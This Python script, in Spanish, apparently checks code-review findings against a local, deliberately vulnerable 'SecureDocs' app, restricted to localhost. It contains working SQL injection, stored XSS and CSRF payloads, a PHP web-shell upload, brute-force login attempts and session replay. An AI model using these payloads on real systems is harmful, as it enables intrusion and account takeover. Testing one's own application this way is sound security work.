"""Explotación local de los hallazgos de la revisión de código.

Uso (solo contra localhost):
    python scripts/explotar.py --base http://127.0.0.1:5000 --etiqueta v1.0

Lee los secretos TOTP de la base local para poder completar el segundo factor
de los usuarios de demostración. Guarda las respuestas HTML relevantes en
docs/evidencias/html/ para las capturas.
"""
import argparse
import hashlib
import os
import re
import sqlite3
import sys
from urllib.parse import urlparse

import pyotp
import requests

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DB = os.path.join(ROOT, "instance", "securedocs.db")
HTML_DIR = os.path.join(ROOT, "docs", "evidencias", "html")
CSRF_RE = re.compile(r'name="csrf_token"[^>]*value="([^"]+)"')
PASSWORDS = {
    "admin": "Admin#SecureDocs26",
    "docente": "Docente#SecureDocs26",
    "docente2": "Docente2#SecureDocs26",
    "estudiante": "Estudiante#SecureDocs26",
}

lines = []


def out(msg=""):
    print(msg)
    lines.append(msg)


def result(name, vulnerable, detail):
    estado = "VULNERABLE" if vulnerable else "PROTEGIDO"
    out(f"[{estado}] {name}: {detail}")


def save_html(base, name, label, html):
    os.makedirs(HTML_DIR, exist_ok=True)
    html = html.replace("<head>", f'<head><base href="{base}/">', 1)
    # La traza de error expone rutas del equipo; se recortan antes de guardar la evidencia.
    for local in (ROOT, ROOT.replace("\\", "/")):
        html = html.replace(os.path.dirname(local), "...")
    filename = f"{name}_{label}.html" if label else f"{name}.html"
    with open(os.path.join(HTML_DIR, filename), "w", encoding="utf-8") as fh:
        fh.write(html)


def secret(username):
    con = sqlite3.connect(DB)
    row = con.execute("SELECT totp_secret FROM users WHERE username = ?", (username,)).fetchone()
    con.close()
    return row[0]


def token(session, url):
    m = CSRF_RE.search(session.get(url).text)
    return {"csrf_token": m.group(1)} if m else {}


def password_step(base, username, password):
    s = requests.Session()
    data = {"username": username, "password": password, **token(s, base + "/login")}
    r = s.post(base + "/login", data=data, allow_redirects=False)
    return s, r


def login(base, username):
    s, r = password_step(base, username, PASSWORDS[username])
    target = urlparse(r.headers.get("Location", "")).path or "/mfa"
    code = pyotp.TOTP(secret(username)).now()
    s.post(base + target, data={"code": code, **token(s, base + target)})
    if s.get(base + "/panel", allow_redirects=False).status_code != 200:
        raise SystemExit(f"No se pudo iniciar sesión como {username}")
    return s


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:5000")
    ap.add_argument("--etiqueta", default="local")
    args = ap.parse_args()
    base, label = args.base.rstrip("/"), args.etiqueta
    if urlparse(base).hostname not in ("127.0.0.1", "localhost"):
        sys.exit("Este script solo se ejecuta contra localhost.")

    out(f"Explotación local de SecureDocs {label} contra {base}")
    out()

    # H6 Evasión del segundo factor
    s, r = password_step(base, "admin", PASSWORDS["admin"])
    panel = s.get(base + "/panel", allow_redirects=False)
    result("H6 Evasión del MFA", panel.status_code == 200,
           f"tras la contraseña, GET /panel sin código TOTP responde {panel.status_code}")

    estudiante = login(base, "estudiante")
    docente = login(base, "docente")
    admin = login(base, "admin")

    # H1 Inyección SQL en el buscador
    payload = "x%' OR 1=1 --"
    r = estudiante.get(base + "/documentos/", params={"q": payload})
    leaked = [t for t in ("Banco de preguntas", "Notas parciales") if t in r.text]
    save_html(base, "h1_sqli", label, r.text)
    result("H1 Inyección SQL", bool(leaked),
           f"estudiante busca {payload!r} y ve {len(leaked)} documentos privados ajenos {leaked}")

    # H2 IDOR
    r = estudiante.get(base + "/documentos/3", allow_redirects=False)
    save_html(base, "h2_idor", label, r.text)
    result("H2 IDOR", r.status_code == 200 and "Banco de preguntas" in r.text,
           f"estudiante pide /documentos/3 (privado de otro usuario) y recibe {r.status_code}")

    # H3 Administración sin control de rol
    r = estudiante.get(base + "/admin/usuarios", allow_redirects=False)
    save_html(base, "h3_admin", label, r.text)
    result("H3 Función de administración sin rol", r.status_code == 200,
           f"estudiante pide /admin/usuarios y recibe {r.status_code}")

    # H4 Hash de contraseñas
    con = sqlite3.connect(DB)
    stored = con.execute("SELECT password_hash FROM users WHERE username='docente'").fetchone()[0]
    con.close()
    md5 = hashlib.md5(PASSWORDS["docente"].encode(), usedforsecurity=False).hexdigest()
    result("H4 Hash débil", stored == md5,
           f"hash guardado de docente = {stored[:40]}...")

    # H5 Enumeración y fuerza bruta
    _, r1 = password_step(base, "noexiste", "x")
    _, r2 = password_step(base, "docente2", "x")
    msg = lambda r: (re.search(r'alert-danger">([^<]+)', r.text) or [None, ""])[1]
    for _ in range(10):
        password_step(base, "docente2", "Intento#Fallido")
    _, r3 = password_step(base, "docente2", PASSWORDS["docente2"])
    save_html(base, "h5_login", label, r1.text)
    result("H5 Enumeración de usuarios", msg(r1) != msg(r2),
           f"usuario inexistente: {msg(r1)!r}; contraseña errada: {msg(r2)!r}")
    result("H5 Sin límite de intentos", r3.status_code == 302,
           f"tras 10 fallos, la contraseña correcta responde {r3.status_code}")

    # H9 XSS almacenado
    xss = ("<img src=x onerror=\"this.outerHTML='<b style=color:red>XSS ejecutado: '"
           "+document.cookie.length+' caracteres de cookie leidos</b>'\">Horario")
    data = {"title": xss, "description": "", "visibility": "publico",
            **token(docente, base + "/documentos/nuevo")}
    docente.post(base + "/documentos/nuevo", data=data,
                 files={"archivo": ("horario.pdf", b"%PDF-1.4\n%horario\n", "application/pdf")})
    r = estudiante.get(base + "/documentos/")
    save_html(base, "h9_xss", label, r.text)
    result("H9 XSS almacenado", xss in r.text,
           "el título con <img onerror> llega sin escapar al listado del estudiante"
           if xss in r.text else "el título llega escapado al listado del estudiante")

    # H10 Subida de archivos
    php = b"<?php system($_GET['c']); ?>"
    data = {"title": "Formato de tesis", "description": "", "visibility": "privado",
            **token(docente, base + "/documentos/nuevo")}
    r = docente.post(base + "/documentos/nuevo", data=data,
                     files={"archivo": ("shell.php", php, "application/pdf")})
    anon = requests.get(base + "/static/uploads/shell.php")
    result("H10 Archivo .php aceptado y público", anon.status_code == 200,
           f"subida de shell.php y GET anónimo a /static/uploads/shell.php responde {anon.status_code}")
    big = b"%PDF-1.4\n" + b"0" * (50 * 1024 * 1024)
    data = {"title": "Archivo de 50 MB", "description": "", "visibility": "privado",
            **token(docente, base + "/documentos/nuevo")}
    r = docente.post(base + "/documentos/nuevo", data=data,
                     files={"archivo": ("grande.pdf", big, "application/pdf")},
                     allow_redirects=False)
    result("H10 Sin límite de tamaño", r.status_code == 302,
           f"subida de 50 MB responde {r.status_code}")

    # H8 CSRF
    r = admin.post(base + "/admin/usuarios/nuevo", allow_redirects=False,
                   headers={"Origin": "http://sitio-atacante.test"},
                   data={"username": "intruso", "email": "intruso@correo.com",
                         "full_name": "Cuenta creada por CSRF", "role": "admin",
                         "password": "Intruso#SecureDocs26"})
    result("H8 CSRF", r.status_code == 302,
           f"POST sin token desde otro origen para crear un admin responde {r.status_code}")

    # H11 Configuración: traza de error y cabeceras
    r = docente.get(base + "/documentos/999")
    save_html(base, "h11_error", label, r.text)
    traza = "Traceback" in r.text
    result("H11 Traza de error expuesta", traza,
           f"/documentos/999 responde {r.status_code}" + (" con la traza completa y el depurador de Werkzeug" if traza else " con una página genérica"))
    faltan = [h for h in ("Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options")
              if h not in r.headers]
    result("H11 Cabeceras de seguridad", bool(faltan), f"faltan {faltan}" if faltan else "presentes")

    # H12 Bitácora
    con = sqlite3.connect(DB)
    tablas = [t[0] for t in con.execute("SELECT name FROM sqlite_master WHERE type='table'")]
    n = con.execute("SELECT COUNT(*) FROM audit_log").fetchone()[0] if "audit_log" in tablas else 0
    con.close()
    result("H12 Sin bitácora", n == 0, f"eventos registrados durante esta prueba: {n}")

    # H7 Sesión que sigue viva tras cerrar sesión
    old = docente.cookies.get("session")
    docente.get(base + "/logout")
    replay = requests.get(base + "/panel", cookies={"session": old}, allow_redirects=False)
    result("H7 Sesión no invalidada", replay.status_code == 200,
           f"cookie copiada antes de salir, reutilizada después: {replay.status_code}")

    with open(os.path.join(ROOT, "docs", "evidencias", f"explotacion_{label}.txt"), "w",
              encoding="utf-8") as fh:
        fh.write("\n".join(lines) + "\n")


if __name__ == "__main__":
    main()
